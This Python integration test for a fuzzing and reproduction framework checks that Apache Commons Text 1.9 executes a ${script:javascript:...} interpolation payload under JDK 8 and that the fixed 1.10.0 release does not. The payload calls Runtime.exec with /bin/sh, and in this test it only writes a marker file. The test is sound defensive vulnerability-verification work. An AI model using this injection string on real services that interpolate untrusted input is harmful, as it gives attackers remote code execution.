"""Actual Commons Text script execution on JDK 8, with a fixed-release control."""
from __future__ import annotations

import hashlib
import json
import os
import time
from pathlib import Path

import pytest

from fbv3 import replay
from fbv3.bundles import export_bundle, verify_bundle
from fbv3.config import JvmConfig, Task
from fbv3.jvm.evidence import save
from fbv3.jvm.reproduction import copy_dependencies
from fbv3.jvm.runner import run
from fbv3.reproduction_oracle import configure
from fbv3.sandbox import docker
from fbv3.source import git_metadata
from fbv3.triage import prepare_reproducer_bundle, run_reproducer, write_reproducer_sources
from test_jvm_ssrf_integration import COMMITS, DEPS, recipe

pytestmark = pytest.mark.docker
CONTENT = b"FBv3 authentic Commons Text script execution\n"
SCRIPT = ('"jaz"+"zer"; Java.type("java.lang.Runtime").getRuntime().exec(Java.to('
          '["/bin/sh","-c","printf \\\"FBv3 authentic Commons Text script execution\\\\n\\\" > '
          '\\\"$FBV3_OUTPUT/executed\\\""],"java.lang.String[]")).waitFor()')
INPUT = ("${script:javascript:" + SCRIPT + "}").encode()


def test_real_script_injection_executes_code_and_fixed_defaults_do_not(tmp_path):
    image = JvmConfig().image + "-jdk8"
    locations = [os.environ.get(key) for key in ("FBV3_TEST_COMMONS_TEXT_SOURCE", "FBV3_TEST_COMMONS_TEXT_FIXED_SOURCE")]
    if not all(locations) or not docker.image_exists(image):
        pytest.skip("set pinned Commons Text sources and install JDK 8")
    sources = [Path(location).resolve() for location in locations]
    for source, commit in zip(sources, COMMITS):
        metadata = git_metadata(source)
        assert metadata["source_commit"] == commit and not metadata["source_dirty"]
    seeds = tmp_path / "seeds"
    seeds.mkdir()
    trigger = seeds / "script-lookup"
    trigger.write_bytes(INPUT)
    sha = hashlib.sha256(INPUT).hexdigest()
    for source, version, dependency in zip(sources, ("1.9", "1.10.0"), DEPS):
        root = tmp_path / version
        build = tmp_path / ("recipe-" + version + ".json")
        value = recipe(dependency)
        value["build_sh"] = value["build_sh"].replace("javac --release 8", "javac -source 8 -target 8")
        save(build, value)
        task = Task.from_dict({"name": "commons-text-script-" + version, "project": "commons-text", "language": "jvm",
            "source_dir": str(source), "output": str(root), "resource_profile": "small",
            "stages": ["integrate", "directed"], "agents": {"max_sessions": 1},
            "integrate": {"allow_network": True, "max_rounds": 1},
            "jvm": {"image": image, "initial_build": str(build), "max_crashes": 1},
            "harness": {"review": False}, "directed": {"mode": "baseline", "duration_seconds": 1,
                "corpus_dirs": [str(seeds)]}, "triage": {"enabled": False, "replay_attempts": 2}})
        result = run(task, deadline=time.monotonic() + 600)
        assert result["status"] == "completed", result.get("end_reason")
        measured = json.loads((root / "results/jvm.json").read_text())
        assert measured["after"]["counters"]["METHOD"]["covered"] > 0
        matching = [row for row in measured["findings"] if row["input_sha256"] == sha
                    and row["fault"]["class"] == "com.code_intelligence.jazzer.api.FuzzerSecurityIssueCritical"]
        assert bool(matching) == (version == "1.9")
        if matching:
            assert matching[0]["stable_replay"]
            fid = "jvm-" + matching[0]["fault"]["signature_short"]
        assert verify_bundle(export_bundle(root, tmp_path / ("text-" + version + ".tar.gz")))["ok"]
    expected = replay.saved_fault(tmp_path / "1.9/results/findings" / fid)
    assert "Script Engine Injection:" in expected["output_tail"]
    app = tmp_path / "production"
    write_reproducer_sources(app, '''mkdir -p "$FBV3_OUTPUT/classes"
python3 "$FBV3_BUNDLE/select_dependency.py" "$FBV3_SOURCE/pom.xml" > "$FBV3_OUTPUT/dependency"
dep="$(cat "$FBV3_OUTPUT/dependency")"
find "$FBV3_SOURCE/src/main/java" -name '*.java' -print > "$FBV3_OUTPUT/sources.list"
javac -source 8 -target 8 -encoding ISO-8859-1 -g -cp "$FBV3_BUNDLE/dependencies/deps/commons-lang3-$dep.jar" -d "$FBV3_OUTPUT/classes" @"$FBV3_OUTPUT/sources.list"
javac -g -cp "$FBV3_OUTPUT/classes" -d "$FBV3_OUTPUT/classes" "$FBV3_BUNDLE/App.java"''',
        '''dep="$(cat "$FBV3_OUTPUT/dependency")"
exec java -Xmx256m -cp "$FBV3_OUTPUT/classes:$FBV3_BUNDLE/dependencies/deps/commons-lang3-$dep.jar" App "$FBV3_INPUT"''',
        {"select_dependency.py": '''import sys,xml.etree.ElementTree as E
ns={'m':'http://maven.apache.org/POM/4.0.0'}
root=E.parse(sys.argv[1]).getroot()
versions=[d.findtext('m:version',namespaces=ns) for d in root.findall('m:dependencies/m:dependency',ns) if d.findtext('m:artifactId',namespaces=ns)=='commons-lang3']
assert len(versions)==1 and versions[0] in ('3.11','3.12.0')
print(versions[0])
''', "App.java": '''import java.nio.file.*;
import java.nio.charset.StandardCharsets;
import org.apache.commons.text.StringSubstitutor;
public final class App {
 public static void main(String[] args) throws Exception {
  System.out.println(StringSubstitutor.createInterpolator().replace(new String(Files.readAllBytes(Paths.get(args[0])),StandardCharsets.UTF_8)));
 }
}'''})
    group = tmp_path / "1.9/lg/jvm"
    runtime = json.loads((group / "jvm-runtime.json").read_text())
    copied = copy_dependencies(app, group / "out/address", runtime,
                               ["deps/commons-lang3-" + version + ".jar" for version in DEPS])
    assert copied["files"] == {"deps/commons-lang3-" + version + ".jar": digest for version, digest in DEPS.items()}
    configure(app, trigger, expected, {"kind": "code_execution_file", "path": "executed",
                                      "sha256": hashlib.sha256(CONTENT).hexdigest()})
    assert prepare_reproducer_bundle(app, trigger)
    for source, version in zip(sources, ("1.9", "1.10.0")):
        for attempt in range(2):
            result = run_reproducer(image=runtime["image"], source=source, artifact=trigger, bundle=app,
                out=tmp_path / f"ordinary-{version}-{attempt}", expected=expected,
                timeout_s=120, memory_mb=1024, cpus=1)
            assert result["phase"] == "run" and not result["incomplete_reason"]
            assert result["matched"] == (version == "1.9")
            assert result["production_oracle"]["matched"] == result["matched"]
            assert result["exit_code"] == 0 and not result["crash_class"]
